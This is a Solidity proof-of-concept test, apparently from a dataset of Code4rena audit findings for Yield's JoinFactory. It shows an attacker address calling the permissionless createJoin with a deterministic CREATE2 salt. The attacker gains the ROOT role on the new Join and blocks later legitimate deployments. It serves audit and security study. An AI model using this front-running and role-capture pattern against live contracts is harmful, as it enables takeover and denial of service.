// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-05-yield__M7
// Bug: JoinFactory.createJoin is permissionless and uses deterministic CREATE2 salt(asset).
// Test shows an attacker pre-deploying a Join for an asset, gaining ROOT and DoSing subsequent createJoin calls.
pragma solidity ^0.8.1;

import "../../contracts/code4rena/2021-05-yield/M7_JoinFactory.sol";

interface Vm {
    function prank(address msgSender) external;
}

contract JoinFactory_poc {
    bool public constant IS_TEST = true;
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    JoinFactory factory;
    address asset = address(0xA55E7);
    address attacker = address(0xBAD);
    address wand = address(0x1111);

    function setUp() public {
        factory = new JoinFactory();
    }

    function test_createJoin_dosSubsequentDeployments() public {
        require(factory.getJoin(asset) == address(0), "join should not exist yet");

        // Attacker permissionlessly creates the Join for `asset`
        vm.prank(attacker);
        address joinAddr = factory.createJoin(asset);

        require(joinAddr != address(0), "join not deployed");
        require(factory.getJoin(asset) == joinAddr, "getJoin mismatch");
        Join join = Join(joinAddr);
        require(join.hasRole(join.ROOT(), attacker), "attacker did not get ROOT");

        // Subsequent legitimate createJoin by Wand/governance reverts due to CREATE2 collision
        vm.prank(wand);
        bool reverted = false;
        try factory.createJoin(asset) returns (address) {
            reverted = false;
        } catch {
            reverted = true;
        }
        require(reverted, "subsequent createJoin should have reverted");
    }
}
